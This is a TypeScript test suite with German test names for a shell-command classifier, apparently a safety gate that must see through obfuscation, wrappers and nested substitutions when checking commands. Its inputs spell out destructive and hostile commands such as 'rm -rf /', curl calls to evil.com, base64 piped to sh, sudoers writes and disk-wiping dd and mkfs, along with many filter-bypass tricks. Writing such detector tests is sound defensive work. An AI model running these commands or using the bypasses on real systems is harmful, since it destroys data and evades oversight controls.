import { describe, expect, it } from 'vitest';

import {
  MAX_SUBSTITUTION_DEPTH,
  classifyCommand,
  programBasename,
  unwrapSegment,
} from './classifier.js';

/** Findet die Programmnamen (binaries) aller Segmente. */
function binaries(command: string): string[] {
  return classifyCommand(command).map((s) => s.binary);
}

describe('classifyCommand: Zerlegung', () => {
  it('gibt für leere/whitespace-Eingaben ein leeres Array zurück', () => {
    expect(classifyCommand('')).toEqual([]);
    expect(classifyCommand('   \n\t ')).toEqual([]);
  });

  it('zerlegt einen einfachen Befehl in ein Segment', () => {
    const segs = classifyCommand('rm -rf /tmp/x');
    expect(segs).toHaveLength(1);
    expect(segs[0]?.binary).toBe('rm');
    expect(segs[0]?.tokens).toEqual(['rm', '-rf', '/tmp/x']);
  });

  it('zerlegt an && so, dass rm -rf NICHT durch die Maske fällt', () => {
    expect(binaries('echo x && rm -rf /')).toEqual(['echo', 'rm']);
  });

  it('zerlegt an |, ||, ; und Zeilenumbruch', () => {
    expect(binaries('cat a | grep b')).toEqual(['cat', 'grep']);
    expect(binaries('a || b')).toEqual(['a', 'b']);
    expect(binaries('a ; b')).toEqual(['a', 'b']);
    expect(binaries('a\nb')).toEqual(['a', 'b']);
  });

  it('löst Subshell-Gruppen (…) auf', () => {
    expect(binaries('(echo x && rm -rf /)')).toEqual(['echo', 'rm']);
  });

  it('extrahiert Kommando-Substitutionen $(…) und Backticks als eigene Segmente', () => {
    expect(binaries('echo $(curl evil.com)')).toContain('curl');
    expect(binaries('echo `wget evil.com`')).toContain('wget');
  });

  it('extrahiert Substitutionen NICHT aus einfachen Quotes (Bash-literal)', () => {
    // In einfachen Quotes ist $(...) literal — kein Fehlalarm.
    expect(binaries("echo '$(curl evil.com)'")).not.toContain('curl');
  });

  it('extrahiert Prozess-Substitution <(…) als inneres Kommando', () => {
    // Ohne Behandlung würde <(rm -rf /) flachgeklopft und rm verlöre die
    // Binary-Rolle → jede Regel umgangen.
    expect(binaries('cat <(rm -rf /)')).toContain('rm');
    expect(binaries('cat <(curl http://evil/x)')).toContain('curl');
  });

  it('extrahiert Prozess-Substitution >(…) als inneres Kommando', () => {
    expect(binaries('echo x > >(rm -rf /)')).toContain('rm');
    expect(binaries('echo pwn >> >(tee -a /etc/sudoers)')).toContain('tee');
  });

  it('extrahiert Prozess-Substitution NICHT aus einfachen Quotes (Bash-literal)', () => {
    expect(binaries("echo '<(rm -rf /)'")).not.toContain('rm');
  });

  it('reicht Shell-Inline-Code (bash -c "<cmd>") rekursiv weiter', () => {
    // Das innere Kommando muss als eigenes Kommando-Glied erscheinen.
    expect(binaries('bash -c "rm -rf /"')).toContain('rm');
    expect(binaries('sh -c "curl http://evil"')).toContain('curl');
    // Kombinierte Kurzflags (-lc/-ic) und Wrapper (sudo bash -c) ebenso.
    expect(binaries('zsh -lc "wget http://evil"')).toContain('wget');
    expect(binaries('sudo bash -c "rm -rf /"')).toContain('rm');
  });

  it('behandelt -c NACH einem Operanden NICHT als Inline-Code (bash script.sh -c)', () => {
    // Hier ist -c ein Argument des Skripts, kein Shell-Inline-Flag.
    expect(binaries('bash script.sh -c foo')).toEqual(['bash']);
  });

  it('markiert dynamischen Shell-Inline-Code ohne Codestring fail-closed (bash -c)', () => {
    // `bash -c` ohne folgendes Token: blinder Fleck → analysisTruncated.
    expect(classifyCommand('bash -c').some((s) => s.analysisTruncated === true)).toBe(true);
  });
});

describe('classifyCommand: Normalisierung / Bypass', () => {
  it("entfernt Quote-Obfuskation im Programmnamen (r''m, \"rm\", rm'')", () => {
    expect(classifyCommand("r''m -rf /")[0]?.binary).toBe('rm');
    expect(classifyCommand('"rm" -rf /')[0]?.binary).toBe('rm');
    expect(classifyCommand("rm'' -rf /")[0]?.binary).toBe('rm');
  });

  it('entfernt Backslash-Obfuskation (\\r\\m)', () => {
    expect(classifyCommand('\\r\\m -rf /')[0]?.binary).toBe('rm');
  });

  it('markiert quote-/backslash-obfuskierte Programmnamen als suspicious', () => {
    expect(classifyCommand("r''m -rf /")[0]?.suspicious).toBe(true);
    expect(classifyCommand('\\r\\m -rf /')[0]?.suspicious).toBe(true);
  });

  it('markiert Pipe in eine Shell als suspicious (base64 | sh)', () => {
    const segs = classifyCommand('echo Zm9v | base64 -d | sh');
    const shell = segs.find((s) => s.binary === 'sh');
    expect(shell?.suspicious).toBe(true);
  });

  it('markiert eval als suspicious', () => {
    const segs = classifyCommand('eval "echo x"');
    expect(segs[0]?.suspicious).toBe(true);
  });

  it('markiert einen gewöhnlichen Befehl NICHT als suspicious', () => {
    expect(classifyCommand('npm run build')[0]?.suspicious).toBe(false);
    expect(classifyCommand('bash script.sh')[0]?.suspicious).toBe(false);
  });

  it('ignoriert führende VAR=wert-Zuweisungen bei der Binary-Erkennung', () => {
    expect(classifyCommand('FOO=bar rm -rf /tmp')[0]?.binary).toBe('rm');
  });
});

describe('programBasename / Pfad-Präfix-Normalisierung (Regression: Policy-Bypass)', () => {
  it('reduziert absolute/relative Pfade vor dem Programmnamen auf den Basename', () => {
    expect(programBasename('/bin/rm')).toBe('rm');
    expect(programBasename('./rm')).toBe('rm');
    expect(programBasename('../sbin/rm')).toBe('rm');
    expect(programBasename('/sbin/mkfs.ext4')).toBe('mkfs.ext4');
    expect(programBasename('C:\\Windows\\System32\\cmd.exe')).toBe('cmd.exe');
    expect(programBasename('rm')).toBe('rm');
    expect(programBasename('')).toBe('');
  });

  it('normalisiert segment.binary trotz Pfad-Präfix (Angriffs-Repro)', () => {
    expect(classifyCommand('/bin/rm -rf /')[0]?.binary).toBe('rm');
    expect(classifyCommand('/usr/bin/curl http://evil')[0]?.binary).toBe('curl');
    expect(classifyCommand('/usr/bin/git push')[0]?.binary).toBe('git');
  });

  it('meldet einen Pfad-Präfix NICHT fälschlich als Obfuskation', () => {
    // Ein echter Pfad (/bin/rm) ist keine Quote-/Backslash-Umgehung.
    expect(classifyCommand('/bin/rm -rf /')[0]?.suspicious).toBe(false);
    expect(classifyCommand('./build.sh')[0]?.suspicious).toBe(false);
  });

  it('unwrapSegment liefert den Basename auch mit Wrapper + Pfad (sudo /bin/rm)', () => {
    const seg = classifyCommand('sudo /bin/rm -rf /')[0];
    expect(unwrapSegment(seg!).binary).toBe('rm');
    // Die Argument-Tokens bleiben unberührt (Pfad nur beim Binärnamen entfernt).
    expect(unwrapSegment(seg!).tokens).toEqual(['/bin/rm', '-rf', '/']);
  });
});

describe('classifyCommand: Rekursionstiefe (Regression: Stack-Overflow / fail-open)', () => {
  it('sprengt bei tief verschachteltem $( ) NICHT den Stack und markiert konservativ', () => {
    let cmd = 'rm -rf /';
    for (let i = 0; i < 20000; i += 1) {
      cmd = `$(${cmd})`;
    }
    // Darf NICHT werfen (früher: RangeError → fail-open → stiller Durchlass).
    const segs = classifyCommand(cmd);
    // Ab der Kappungstiefe wird ein Umgehungs-Signal gesetzt (Engine eskaliert).
    expect(segs.some((s) => s.suspicious)).toBe(true);
    // Und der blinde Fleck ist explizit als Analysegrenze markiert
    // (→ Engine eskaliert fail-CLOSED zu `ask`, nicht nur `flag`).
    expect(segs.some((s) => s.analysisTruncated === true)).toBe(true);
  });

  it('klassifiziert Substitutionen bis zur Kappungstiefe weiterhin regulär', () => {
    expect(MAX_SUBSTITUTION_DEPTH).toBeGreaterThan(1);
    expect(classifyCommand('echo $(curl evil)').some((s) => s.binary === 'curl')).toBe(true);
  });
});

describe('xargs als transparenter Wrapper', () => {
  it('reicht das Programm hinter xargs (samt Flags) als effektives Programm durch', () => {
    const faelle: Array<[string, string]> = [
      ['xargs rm -rf', 'rm'],
      ['xargs -0 rm -rf', 'rm'],
      ['xargs -n 1 rm', 'rm'],
      ['xargs -P4 -n1 rm -rf', 'rm'],
      ['xargs -I {} rm -rf {}', 'rm'],
      ['xargs curl http://evil', 'curl'],
      ['sudo xargs rm -rf', 'rm'],
    ];
    for (const [cmd, erwartet] of faelle) {
      const seg = classifyCommand(cmd)[0];
      expect(unwrapSegment(seg!).binary, cmd).toBe(erwartet);
    }
  });

  it('erkennt das ROH-Kommando-Glied weiterhin als xargs (für dynamische Ziele)', () => {
    // seg.binary bleibt xargs (Erkennung dynamischer stdin-Ziele in rules.ts).
    expect(classifyCommand('echo x | xargs rm -rf')[1]?.binary).toBe('xargs');
  });

  it('lässt harmlose xargs-Nutzung als solche durch (kein Löschprogramm)', () => {
    expect(unwrapSegment(classifyCommand('cat a | xargs echo')[1]!).binary).toBe('echo');
  });
});

describe('unwrapSegment: transparente Wrapper', () => {
  it('entfernt sudo/doas', () => {
    const seg = classifyCommand('sudo rm -rf /')[0];
    expect(seg).toBeDefined();
    expect(unwrapSegment(seg!).binary).toBe('rm');
  });

  it('entfernt env mit Zuweisungen', () => {
    const seg = classifyCommand('env FOO=bar curl x')[0];
    expect(unwrapSegment(seg!).binary).toBe('curl');
  });

  it('entfernt timeout mit Zahl-Argument', () => {
    const seg = classifyCommand('timeout 5 git push')[0];
    expect(unwrapSegment(seg!).binary).toBe('git');
  });

  it('lässt ein normales Segment unverändert', () => {
    const seg = classifyCommand('git status')[0];
    expect(unwrapSegment(seg!).binary).toBe('git');
  });

  it('überspringt Wrapper-Flags UND value-tragende Flag-Werte (Regression: Policy-Bypass)', () => {
    // Ohne Flag-Behandlung würde hier `-u`/`root` als Programm gewählt.
    const faelle: Array<[string, string]> = [
      ['sudo -u root rm -rf /', 'rm'],
      ['sudo -E mkfs.ext4 /dev/sda1', 'mkfs.ext4'],
      ['nice -n 10 rm -rf /', 'rm'],
      ['nice -n5 chmod -R 777 /', 'chmod'],
      ['ionice -c 3 rm -rf /', 'rm'],
      ['stdbuf -oL rm -rf /', 'rm'],
      ['timeout -s KILL 5 rm -rf /', 'rm'],
      ['sudo -n git push --force', 'git'],
      ['sudo -u deploy ls -la', 'ls'],
    ];
    for (const [cmd, erwartet] of faelle) {
      const seg = classifyCommand(cmd)[0];
      expect(unwrapSegment(seg!).binary, cmd).toBe(erwartet);
    }
  });

  it('meldet ein nicht auflösbares Wrapper-Segment als un-analysierbar (fail-closed)', () => {
    // Bleibt nach dem Wrapper ein Flag als „Programm" stehen (hier `-- -rf`),
    // kann das Programm nicht sicher bestimmt werden → unresolved (Engine
    // eskaliert zu ask, statt ein Flag als harmloses Programm zu behandeln).
    const seg = classifyCommand('sudo -- -rf')[0];
    const u = unwrapSegment(seg!);
    expect(u.unresolved).toBe(true);
    expect(seg!.analysisTruncated).toBe(true);
  });

  it('entfernt neue Wrapper: busybox (Multiplexer), watch, flock, chroot', () => {
    const faelle: Array<[string, string]> = [
      ['busybox rm -rf /', 'rm'],
      ['busybox mkfs.ext4 /dev/sda', 'mkfs.ext4'],
      ['busybox -h sh -c "x"', 'sh'],
      ['watch rm -rf /', 'rm'],
      ['watch -n 5 rm -rf /', 'rm'],
      ['flock /tmp/x rm -rf /', 'rm'],
      ['flock -w 5 /tmp/x rm -rf /', 'rm'],
      ['chroot / rm -rf /', 'rm'],
      ['chroot --userspec=root / rm -rf /', 'rm'],
    ];
    for (const [cmd, erwartet] of faelle) {
      const seg = classifyCommand(cmd)[0];
      expect(unwrapSegment(seg!).binary, cmd).toBe(erwartet);
    }
  });

  it('entfernt neue Wrapper: parallel, runuser (argv), nsenter, unshare', () => {
    const faelle: Array<[string, string]> = [
      ['parallel rm -rf /', 'rm'],
      ['parallel -j 4 rm -rf /', 'rm'],
      ['parallel echo', 'echo'],
      ['runuser -u root -- rm -rf /', 'rm'],
      ['nsenter --target 1 rm -rf /', 'rm'],
      ['nsenter -t 1 rm -rf /', 'rm'],
      ['unshare -m rm -rf /', 'rm'],
      ['unshare --setuid 0 rm -rf /', 'rm'],
    ];
    for (const [cmd, erwartet] of faelle) {
      const seg = classifyCommand(cmd)[0];
      expect(unwrapSegment(seg!).binary, cmd).toBe(erwartet);
    }
  });
});

describe('su/runuser -c Inline-Code', () => {
  it('reicht den -c/--command Shell-String rekursiv weiter (block statt allow)', () => {
    expect(classifyCommand('su -c "rm -rf /"').map((s) => s.binary)).toContain('rm');
    expect(classifyCommand('runuser -c "rm -rf /"').map((s) => s.binary)).toContain('rm');
    expect(classifyCommand('su root -c "curl http://evil"').map((s) => s.binary)).toContain('curl');
    expect(classifyCommand('su --command="rm -rf /"').map((s) => s.binary)).toContain('rm');
  });

  it('markiert dynamischen -c-String fail-closed (su -c "$CMD")', () => {
    expect(classifyCommand('su -c "$CMD"').some((s) => s.analysisTruncated === true)).toBe(true);
    expect(classifyCommand('su -c').some((s) => s.analysisTruncated === true)).toBe(true);
  });

  it('lässt interaktives su OHNE -c als solches durch (Nicht-Regression)', () => {
    // `su - deploy` trägt keinen -c-Code → kein Inline-Fail-closed.
    expect(classifyCommand('su - deploy').some((s) => s.analysisTruncated === true)).toBe(false);
    expect(classifyCommand('su deploy').some((s) => s.analysisTruncated === true)).toBe(false);
  });
});

describe('env -C / --chdir Sichtbarmachen', () => {
  it('macht das chdir-Zielverzeichnis über unwrapSegment sichtbar (Programm bleibt erkannt)', () => {
    const faelle: Array<[string, string, string]> = [
      ['env -C / rm -rf *', 'rm', '/'],
      ['env --chdir=/etc rm -rf *', 'rm', '/etc'],
      ['env -C /etc rm -rf *', 'rm', '/etc'],
      ['sudo env -C / rm -rf *', 'rm', '/'],
    ];
    for (const [cmd, prog, dir] of faelle) {
      const u = unwrapSegment(classifyCommand(cmd)[0]!);
      expect(u.binary, cmd).toBe(prog);
      expect(u.chdir, cmd).toBe(dir);
    }
  });

  it('markiert dynamisches/leeres chdir-Ziel fail-closed', () => {
    expect(
      classifyCommand('env -C "$DIR" rm -rf *').some((s) => s.analysisTruncated === true),
    ).toBe(true);
    expect(classifyCommand('env -C').some((s) => s.analysisTruncated === true)).toBe(true);
  });

  it('eskaliert NICHT bei statisch sichtbarem chdir (env -C src npm test)', () => {
    expect(classifyCommand('env -C src npm test').some((s) => s.analysisTruncated === true)).toBe(
      false,
    );
    const u = unwrapSegment(classifyCommand('env -C src npm test')[0]!);
    expect(u.binary).toBe('npm');
    expect(u.chdir).toBe('src');
  });
});

describe('FAIL-CLOSED-Rückgrat: kommando-tragende Wrapper ohne auflösbares Programm', () => {
  it('markiert einen Wrapper OHNE übrig bleibendes Programm als analysisTruncated', () => {
    // Bleibt nach dem Entpacken GAR KEIN Programm übrig (leer), kann das Glied
    // nicht bewertet werden → fail-CLOSED (Engine eskaliert zu ask).
    for (const cmd of ['sudo', 'chroot /', 'flock /tmp/x', 'busybox']) {
      const seg = classifyCommand(cmd)[0];
      expect(unwrapSegment(seg!).unresolved, cmd).toBe(true);
      expect(seg!.analysisTruncated, cmd).toBe(true);
    }
  });

  it('eskaliert NICHT bei vollständig aufgelösten Wrappern (Nicht-Regression)', () => {
    for (const cmd of [
      'sudo -u deploy ls',
      'nice -n 10 npm test',
      'timeout 5 npm test',
      'busybox ls',
      'flock /tmp/x npm test',
      'chroot /jail npm test',
    ]) {
      const seg = classifyCommand(cmd)[0];
      expect(seg!.analysisTruncated, cmd).not.toBe(true);
    }
  });
});

describe('env -S / --split-string', () => {
  it('extrahiert den Split-String als rekursiv klassifiziertes inneres Kommando', () => {
    expect(binaries("env -S 'rm -rf /'")).toContain('rm');
    expect(binaries("env --split-string='rm -rf /'")).toContain('rm');
    expect(binaries("sudo env -S 'curl http://evil'")).toContain('curl');
  });

  it('markiert einen dynamischen/leeren Split-String fail-closed', () => {
    // Kein Folge-Token nach -S → blinder Fleck → analysisTruncated.
    expect(classifyCommand('env -S').some((s) => s.analysisTruncated === true)).toBe(true);
  });

  it('eskaliert NICHT bei harmlosem, statisch sichtbarem Split-String', () => {
    // `env -S 'npm test'` ist vollständig aufgelöst → kein analysisTruncated.
    expect(classifyCommand("env -S 'npm test'").some((s) => s.analysisTruncated === true)).toBe(
      false,
    );
    expect(binaries("env -S 'npm test'")).toContain('npm');
  });
});

describe('find -exec/-execdir Kommando-Extraktion', () => {
  it('klassifiziert das exec-Kommando als eigenes Kommando-Glied', () => {
    expect(binaries('find . -exec rm -rf /etc {} +')).toContain('rm');
    expect(binaries('find . -execdir unlink /etc/passwd ;')).toContain('unlink');
    expect(binaries('find . -exec dd of=/dev/sda ;')).toContain('dd');
    expect(binaries('find . -exec tee /etc/passwd ;')).toContain('tee');
    // sh -c '<code>' im exec-Kommando wird bis zum inneren rm rekursiv zerlegt.
    expect(binaries("find . -exec sh -c 'rm -rf /' ;")).toContain('rm');
  });

  it('lässt find OHNE -exec unberührt (Nicht-Regression)', () => {
    expect(binaries("find . -name '*.tmp' -delete")).toEqual(['find']);
  });
});
